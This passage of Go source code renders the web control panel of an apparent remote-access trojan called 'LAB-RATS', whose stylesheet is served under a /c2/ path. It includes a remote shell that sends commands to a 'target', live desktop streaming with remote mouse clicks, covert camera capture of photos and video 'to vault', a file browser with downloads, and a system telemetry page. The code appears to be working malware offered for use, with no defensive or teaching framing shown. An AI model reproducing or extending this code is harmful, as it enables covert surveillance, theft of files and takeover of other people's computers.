      <button onclick="executeShell()" class="btn btn-small" style="border-color: var(--neon-green); color: var(--neon-green); background: rgba(57, 255, 20, 0.08); font-family: 'Orbitron', sans-serif !important;">EXECUTE</button>
      <button onclick="document.getElementById('shell-output').innerHTML=''" class="btn btn-small" style="border-color: #333; color: #888; font-family: 'Orbitron', sans-serif !important;">CLEAR_SCREEN</button>
    </div>
    <div style="display:flex; gap:8px; flex-wrap:wrap; justify-content:center; margin-top:15px; width:100%%;">
      <button onclick="sendQuickCmd('sysinfo')" class="btn btn-small" style="border-color: var(--neon-cyan); color: var(--neon-cyan); background: rgba(0, 242, 255, 0.05); font-family: 'Orbitron', sans-serif !important;">SYSTEM INFO</button>
      <button onclick="sendQuickCmd('ip a || ifconfig || ipconfig')" class="btn btn-small" style="border-color: var(--neon-cyan); color: var(--neon-cyan); background: rgba(0, 242, 255, 0.05); font-family: 'Orbitron', sans-serif !important;">IP CONFIG</button>
      <button onclick="sendQuickCmd('ps aux || tasklist')" class="btn btn-small" style="border-color: var(--neon-cyan); color: var(--neon-cyan); background: rgba(0, 242, 255, 0.05); font-family: 'Orbitron', sans-serif !important;">ACTIVE PROCESSES</button>
    </div>
  </div>
</div>
<script>
let commandHistory = [];
let historyIndex = -1;

function executeShell() {
  const input = document.getElementById('shell-cmd');
  const output = document.getElementById('shell-output');
  if(!input || !input.value.trim()) return;
  const cmd = input.value.trim();
  input.value = '';

  if (cmd.toLowerCase() === 'clear') {
    output.innerHTML = '';
    return;
  }

  if (commandHistory.length === 0 || commandHistory[commandHistory.length - 1] !== cmd) {
    commandHistory.push(cmd);
  }
  historyIndex = commandHistory.length;

  output.innerHTML += '<div><span style="color:var(--neon-yellow); font-family: \'JetBrains Mono\', monospace;">$ ' + escapeHtml(cmd) + '</span></div>';

  fetch('/terminal/exec', {
    method: 'POST',
    headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
    body: 'cmd=' + encodeURIComponent(cmd)
  })
  .then(r => r.json())
  .then(data => {
    output.innerHTML += '<pre style="color:var(--terminal-green); font-family: \'JetBrains Mono\', monospace; margin:5px 0; white-space: pre-wrap; word-break: break-all;">' + escapeHtml(data.output) + '</pre>';
    output.scrollTop = output.scrollHeight;
    if(data.pwd) {
      const prompt = document.getElementById('terminal-prompt');
      if(prompt) prompt.innerText = 'target@' + '%s' + ':' + data.pwd + '$';
    }
  })
  .catch(err => {
    output.innerHTML += '<div style="color:var(--danger);">[ERROR] Command dispatch failed.</div>';
  });
}

function sendQuickCmd(cmd) {
  const el = document.getElementById('shell-cmd');
  if(el) { el.value = cmd; executeShell(); }
}

function escapeHtml(text) {
  return text.replace(/&/g, "&amp;").replace(/</g, "&lt;").replace(/>/g, "&gt;");
}

const cmdInput = document.getElementById('shell-cmd');
if (cmdInput) {
  cmdInput.addEventListener('keydown', function(e) {
    if (e.key === 'ArrowUp') {
      e.preventDefault();
      if (commandHistory.length > 0) {
        if (historyIndex > 0) {
          historyIndex--;
        }
        cmdInput.value = commandHistory[historyIndex] || '';
      }
    } else if (e.key === 'ArrowDown') {
      e.preventDefault();
      if (commandHistory.length > 0) {
        if (historyIndex < commandHistory.length - 1) {
          historyIndex++;
          cmdInput.value = commandHistory[historyIndex] || '';
        } else {
          historyIndex = commandHistory.length;
          cmdInput.value = '';
        }
      }
    } else if (e.key === 'Enter') {
      executeShell();
    }
  });
}
</script>
</body>
</html>`, navHeader, runtime.GOOS, runtime.GOARCH, dir, runtime.GOOS, dir, runtime.GOOS)
	return html
}

func renderGhostPage() string {
	navHeader := renderNavHeader("ghost")
	return fmt.Sprintf(`<!DOCTYPE html>
<html>
<head>
<title>LAB-RATS | DESKTOP SCREEN STREAM</title>
<link href="https://fonts.googleapis.com/css2?family=Aldrich&family=JetBrains+Mono:wght@400;700&family=Orbitron:wght@400;600;700;800;900&display=swap" rel="stylesheet">
<link rel="stylesheet" href="/c2/style.css">
<style>
body, h1, h2, h3, .btn, button, .nav a { font-family: 'Orbitron', sans-serif !important; }
</style>
</head>
<body>
<div class="container" style="padding-top: 1cm !important;">
  %s
  <div class="card" style="border-left: 3px solid var(--neon-cyan); text-align: center;">
    <h2 style="color: var(--neon-cyan); font-family: 'Orbitron', sans-serif !important;">LIVE_DESKTOP_SCREEN_FEED</h2>
    <p style="color: #aaa; font-size: 0.72rem; margin-top: 5px; font-family: monospace;">[INTERACTIVE MODE] Click anywhere on the screen feed to dispatch a remote mouse click.</p>

    <div style="margin: 20px auto; width: 100%%; max-width: 800px; background: #000; border: 2px solid var(--neon-cyan); border-radius: 12px; overflow: hidden; padding: 10px; cursor: crosshair;">
      <img id="desktop-feed" style="width: 100%%; height: auto; display: block; border-radius: 8px; user-select: none; -webkit-user-drag: none;" src="" alt="Awaiting Desktop Stream...">
    </div>

    <div style="display: flex; gap: 10px; justify-content: center; flex-wrap: wrap; margin-top: 15px;">
      <button id="ghost-start-btn" onclick="startGhostStream()" class="btn btn-small" style="border-color: var(--neon-cyan); color: var(--neon-cyan); background: rgba(0, 242, 255, 0.08); font-family: 'Orbitron', sans-serif !important;">START STREAM</button>
      <button id="ghost-stop-btn" onclick="stopGhostStream()" class="btn btn-small" style="border-color: var(--danger); color: var(--danger); background: rgba(255, 49, 49, 0.08); font-family: 'Orbitron', sans-serif !important;">STOP STREAM</button>
      <button onclick="snapGhostScreenshot()" class="btn btn-small" style="border-color: var(--neon-green); color: var(--neon-green); background: rgba(57, 255, 20, 0.08); font-family: 'Orbitron', sans-serif !important;">SNAP SCREENSHOT</button>
    </div>

    <div id="ghost-status" style="margin-top: 15px; font-size: 0.72rem; color: #888; font-family: monospace;">STATUS: READY</div>
  </div>
</div>
<script>
let ghostInterval = null;

function refreshGhostFrame() {
  if (!ghostInterval) return;
  fetch('/ghost/frame')
  .then(r => r.text())
  .then(data => {
    if (!ghostInterval) return;
    if (data && data.startsWith('data:image')) {
      document.getElementById('desktop-feed').src = data;
      const statusEl = document.getElementById('ghost-status');
      if (statusEl) {
        statusEl.innerText = 'STATUS: SCREEN_STREAM_ACTIVE // LIVE_FRAME';
        statusEl.style.color = 'var(--neon-cyan)';
      }
    }
  })
  .catch(() => {});
}

function startGhostStream() {
  if (ghostInterval) clearInterval(ghostInterval);
  ghostInterval = setInterval(refreshGhostFrame, 1500);
  refreshGhostFrame();
  const statusEl = document.getElementById('ghost-status');
  if (statusEl) {
    statusEl.innerText = 'STATUS: STREAM_STARTING...';
    statusEl.style.color = 'var(--neon-cyan)';
  }
}

function stopGhostStream() {
  if (ghostInterval) {
    clearInterval(ghostInterval);
    ghostInterval = null;
  }
  const statusEl = document.getElementById('ghost-status');
  if (statusEl) {
    statusEl.innerText = 'STATUS: STREAM_PAUSED';
    statusEl.style.color = 'var(--neon-yellow)';
  }
}

function snapGhostScreenshot() {
  const statusEl = document.getElementById('ghost-status');
  if (statusEl) {
    statusEl.innerText = 'STATUS: CAPTURING_DESKTOP_SCREENSHOT...';
    statusEl.style.color = 'var(--neon-green)';
  }
  fetch('/ghost/frame')
  .then(r => r.text())
  .then(data => {
    if (data && data.startsWith('data:image')) {
      document.getElementById('desktop-feed').src = data;
    }
    if (statusEl) {
      statusEl.innerText = 'STATUS: SCREENSHOT_CAPTURED_TO_VAULT';
      statusEl.style.color = 'var(--neon-green)';
    }
  })
  .catch(() => {});
}

const feedImg = document.getElementById('desktop-feed');
if (feedImg) {
  feedImg.addEventListener('click', function(e) {
    const rect = feedImg.getBoundingClientRect();
    const clickX = Math.round(((e.clientX - rect.left) / rect.width) * 100);
    const clickY = Math.round(((e.clientY - rect.top) / rect.height) * 100);

    const statusEl = document.getElementById('ghost-status');
    if (statusEl) {
      statusEl.innerText = 'STATUS: DISPATCHED_CLICK (' + clickX + '%%, ' + clickY + '%%)';
      statusEl.style.color = 'var(--neon-yellow)';
    }

    fetch('/ghost/click?percentX=' + clickX + '&percentY=' + clickY, { method: 'POST' })
    .then(() => {
      if (ghostInterval) setTimeout(refreshGhostFrame, 300);
    });
  });
}
</script>
</body>
</html>`, navHeader)
}

func renderCameraPage() string {
	navHeader := renderNavHeader("camera")
	return fmt.Sprintf(`<!DOCTYPE html>
<html>
<head>
<title>LAB-RATS | OPTICS</title>
<link href="https://fonts.googleapis.com/css2?family=Aldrich&family=JetBrains+Mono:wght@400;700&family=Orbitron:wght@400;600;700;800;900&display=swap" rel="stylesheet">
<link rel="stylesheet" href="/c2/style.css">
<style>
body, h1, h2, h3, .btn, button, .nav a { font-family: 'Orbitron', sans-serif !important; }
</style>
</head>
<body>
<div class="container" style="padding-top: 1cm !important;">
  %s
  <div class="card" style="border-left: 3px solid var(--neon-green); text-align: center;">
    <h2 style="color: var(--neon-green); font-family: 'Orbitron', sans-serif !important;">DESKTOP_OPTICS_HUB</h2>
    <p style="color: #aaa; font-size: 0.72rem; margin-top: 5px; font-family: monospace;">[COVERT OPTICS STREAM & RECONNAISSANCE]</p>

    <div style="margin: 20px auto; width: 100%%; max-width: 800px; background: #000; border: 2px solid var(--neon-green); border-radius: 12px; overflow: hidden; padding: 10px;">
      <img id="optics-feed" style="width: 100%%; height: auto; display: block; border-radius: 8px;" src="" alt="Awaiting Desktop Optics Feed...">
    </div>

    <div style="display: flex; gap: 10px; justify-content: center; flex-wrap: wrap; margin-top: 15px;">
      <button id="stream-start-btn" onclick="startOpticsStream()" class="btn btn-small" style="border-color: var(--neon-green); color: var(--neon-green); background: rgba(57, 255, 20, 0.08); font-family: 'Orbitron', sans-serif !important;">START STREAM</button>
      <button id="stream-stop-btn" onclick="stopOpticsStream()" class="btn btn-small" style="border-color: var(--danger); color: var(--danger); background: rgba(255, 49, 49, 0.08); font-family: 'Orbitron', sans-serif !important;">STOP STREAM</button>
      <button onclick="snapOpticsPhoto()" class="btn btn-small" style="border-color: var(--neon-cyan); color: var(--neon-cyan); background: rgba(0, 242, 255, 0.05); font-family: 'Orbitron', sans-serif !important;">SNAP PHOTO</button>
      <button onclick="recordOpticsVideo()" class="btn btn-small" style="border-color: var(--neon-yellow); color: var(--neon-yellow); background: rgba(255, 255, 0, 0.05); font-family: 'Orbitron', sans-serif !important;">RECORD 10S VIDEO</button>
    </div>

    <div id="optics-status" style="margin-top: 15px; font-size: 0.72rem; color: #888; font-family: monospace;">STATUS: READY</div>
  </div>
</div>
<script>
let opticsInterval = null;

function refreshOptics() {
  if (!opticsInterval) return;
  fetch('/camera/frame')
  .then(r => r.text())
  .then(data => {
    if (!opticsInterval) return;
    if (data && data.startsWith('data:image')) {
      document.getElementById('optics-feed').src = data;
      const statusEl = document.getElementById('optics-status');
      if (statusEl && !statusEl.innerText.includes('RECORDING')) {
        statusEl.innerText = 'STATUS: STREAM_ACTIVE // LIVE_OPTICS_FRAME';
        statusEl.style.color = 'var(--neon-green)';
      }
    }
  })
  .catch(() => {});
}

function startOpticsStream() {
  fetch('/camera/start', { method: 'POST' }).catch(() => {});
  if (opticsInterval) clearInterval(opticsInterval);
  refreshOptics();
  opticsInterval = setInterval(refreshOptics, 1500);
  const statusEl = document.getElementById('optics-status');
  if (statusEl) {
    statusEl.innerText = 'STATUS: STREAM_STARTING...';
    statusEl.style.color = 'var(--neon-cyan)';
  }
}

function stopOpticsStream() {
  fetch('/camera/stop', { method: 'POST' }).catch(() => {});
  if (opticsInterval) {
    clearInterval(opticsInterval);
    opticsInterval = null;
  }
  const statusEl = document.getElementById('optics-status');
  if (statusEl) {
    statusEl.innerText = 'STATUS: STREAM_PAUSED';
    statusEl.style.color = 'var(--neon-yellow)';
  }
}

function snapOpticsPhoto() {
  const statusEl = document.getElementById('optics-status');
  if (statusEl) {
    statusEl.innerText = 'STATUS: CAPTURING_HIGH_RES_SNAP...';
    statusEl.style.color = 'var(--neon-cyan)';
  }
  fetch('/camera/photo')
  .then(r => r.text())
  .then(data => {
    if (data && data.startsWith('data:image')) {
      document.getElementById('optics-feed').src = data;
    }
    if (statusEl) {
      statusEl.innerText = 'STATUS: PHOTO_CAPTURED_TO_VAULT';
      statusEl.style.color = 'var(--neon-cyan)';
    }
  })
  .catch(() => {});
}

function recordOpticsVideo() {
  const statusEl = document.getElementById('optics-status');
  if (statusEl) {
    statusEl.innerText = 'STATUS: RECORDING_10S_VIDEO...';
    statusEl.style.color = 'var(--danger)';
  }
  startOpticsStream();
  setTimeout(() => {
    stopOpticsStream();
    if (statusEl) {
      statusEl.innerText = 'STATUS: VIDEO_RECORDING_SAVED';
      statusEl.style.color = 'var(--neon-green)';
    }
  }, 10000);
}
</script>
</body>
</html>`, navHeader)
}

func renderFilesPage(targetDir string) string {
	if targetDir != "" {
		err := os.Chdir(targetDir)
		if err == nil {
			currentDir, _ = os.Getwd()
		}
	} else {
		currentDir, _ = os.Getwd()
	}

	files, _ := os.ReadDir(currentDir)
	navHeader := renderNavHeader("files")

	parentDir := filepath.Dir(currentDir)
	filesListHtml := fmt.Sprintf(`<tr style="border-bottom: 1px solid rgba(0,242,255,0.15);">
		<td style="padding: 10px;"><a href="/files?dir=%s" style="color:var(--neon-cyan); font-weight:bold; text-decoration:none; font-family: monospace;"><span style="color:var(--neon-cyan);">[DIR]</span> [.. PARENT DIRECTORY]</a></td>
		<td style="padding: 10px; color: #888; font-family: monospace;">DIR</td>
		<td style="padding: 10px; color: #888; font-family: monospace;">-</td>
	</tr>`, url.QueryEscape(parentDir))

	for _, f := range files {
		info, _ := f.Info()
		sizeStr := "DIR"
		fullPath := filepath.Join(currentDir, f.Name())

		if f.IsDir() {
			filesListHtml += fmt.Sprintf(`<tr style="border-bottom: 1px solid rgba(0,242,255,0.1);">
				<td style="padding: 10px;"><a href="/files?dir=%s" style="color:var(--neon-cyan); font-weight:bold; text-decoration:none; font-family: monospace;"><span style="color:var(--neon-cyan);">[DIR]</span> %s</a></td>
				<td style="padding: 10px; color: var(--neon-cyan); font-family: monospace;">%s</td>
				<td style="padding: 10px; color: #888; font-family: monospace;">-</td>
			</tr>`, url.QueryEscape(fullPath), f.Name(), sizeStr)
		} else {
			if info != nil {
				sizeStr = fmt.Sprintf("%d B", info.Size())
			}
			filesListHtml += fmt.Sprintf(`<tr style="border-bottom: 1px solid rgba(0,242,255,0.1);">
				<td style="padding: 10px; color: #fff; font-family: monospace;"><span style="color:#aaa;">[FILE]</span> %s</td>
				<td style="padding: 10px; color: #aaa; font-family: monospace;">%s</td>
				<td style="padding: 10px;"><a href="/files/download?file=%s" class="btn btn-small" style="border-color:var(--neon-green); color:var(--neon-green); background:rgba(57,255,20,0.08); text-decoration:none; padding:3px 8px; font-size:0.65rem;">DOWNLOAD</a></td>
			</tr>`, f.Name(), sizeStr, url.QueryEscape(fullPath))
		}
	}

	return fmt.Sprintf(`<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<title>LAB-RATS | FILES</title>
<link href="https://fonts.googleapis.com/css2?family=Aldrich&family=JetBrains+Mono:wght@400;700&family=Orbitron:wght@400;600;700;800;900&display=swap" rel="stylesheet">
<link rel="stylesheet" href="/c2/style.css">
<style>
body, h1, h2, h3, .btn, button, .nav a { font-family: 'Orbitron', sans-serif !important; }
</style>
</head>
<body>
<div class="container" style="padding-top: 1cm !important;">
  %s
  <div class="card" style="border-left: 3px solid var(--neon-cyan);">
    <h2 style="color: var(--neon-cyan); font-family: 'Orbitron', sans-serif !important;">DESKTOP_FILE_SYSTEM</h2>
    <p style="color:#aaa; font-size:0.8rem; margin-bottom:15px; font-family: monospace;">Active Directory: <b style="color:var(--neon-green);">%s</b></p>
    <table style="width:100%%; border-collapse:collapse;">
      <thead>
        <tr style="color:var(--neon-cyan); text-align:left; border-bottom:1px solid rgba(0,242,255,0.3);">
          <th style="padding:10px; font-family: 'Orbitron', sans-serif !important;">Name</th>
          <th style="padding:10px; font-family: 'Orbitron', sans-serif !important;">Size</th>
          <th style="padding:10px; font-family: 'Orbitron', sans-serif !important;">Action</th>
        </tr>
      </thead>
      <tbody>
        %s
      </tbody>
    </table>
  </div>
</div>
</body>
</html>`, navHeader, currentDir, filesListHtml)
}

func renderDevicePage() string {
	navHeader := renderNavHeader("device")
	return fmt.Sprintf(`<!DOCTYPE html>
<html>
<head>
<title>LAB-RATS | HARDWARE</title>
<link href="https://fonts.googleapis.com/css2?family=Aldrich&family=JetBrains+Mono:wght@400;700&family=Orbitron:wght@400;600;700;800;900&display=swap" rel="stylesheet">
<link rel="stylesheet" href="/c2/style.css">
<style>
body, h1, h2, h3, .btn, button, .nav a { font-family: 'Orbitron', sans-serif !important; }
</style>
</head>
<body>
<div class="container" style="padding-top: 1cm !important;">
  %s
  <div class="card" style="border-left: 3px solid #9333ea;">
    <h2 style="color: #a855f7; font-family: 'Orbitron', sans-serif !important;">DESKTOP_HARDWARE_TELEMETRY</h2>
    <pre style="background:#000; color:var(--neon-cyan); padding:20px; border-radius:12px; font-family:monospace;">%s</pre>
  </div>
</div>
</body>
</html>`, navHeader, getSysInfo())
}
